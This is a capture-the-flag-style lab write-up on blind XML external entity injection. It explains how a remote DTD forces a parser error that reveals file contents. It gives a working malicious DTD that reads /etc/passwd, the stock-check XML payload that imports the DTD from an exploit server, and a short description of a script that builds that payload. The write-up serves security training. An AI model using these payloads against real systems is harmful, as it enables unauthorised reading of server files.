# Exploiting blind XXE to retrieve data via error messages

## Lab Information
- Vulnerability section: XML external entity (XXE) injection
- Difficulty: Practitioner

## 1. Lab Objective

Use an external DTD to cause an XML parsing error that includes the contents of `/etc/passwd`.

## 2. Vulnerability Explanation

Although the application does not reflect entity values in a normal response, its parser reports errors. A remote DTD can read a local file and place that value into an invalid system identifier, causing the resulting error message to disclose the file contents.

## 3. Solution Walkthrough

1. Save a DTD that defines a file entity and constructs an invalid file reference containing that entity:

   ```dtd
   <!ENTITY % file SYSTEM "file:///etc/passwd">
   <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'file:///invalid/%file;'>">
   %eval;
   %exfil;
   ```

   ![Malicious DTD](img/1.png)

2. Host the DTD on the exploit server and record its URL.

   ![Hosted DTD URL](img/2.png)

3. Import the remote DTD from the stock-check request:

   ```xml
   <!DOCTYPE foo [<!ENTITY % xxe SYSTEM "YOUR-DTD-URL"> %xxe;]>
   ```

   ![Remote DTD request](img/3.png)

4. Inspect the parser error for the `/etc/passwd` content embedded in the invalid path.

## 4. Python Script

`exploit.py` prints the stock-check XML that imports the external DTD. It accepts a required `dtd_url` argument and an optional `--product-id` argument. It does not generate or host the DTD; it formats the lab-specific reference to it.

## Supporting Files

- `exploit.py` formats the external-DTD error-triggering payload.
- `img/` contains the walkthrough screenshots embedded above.
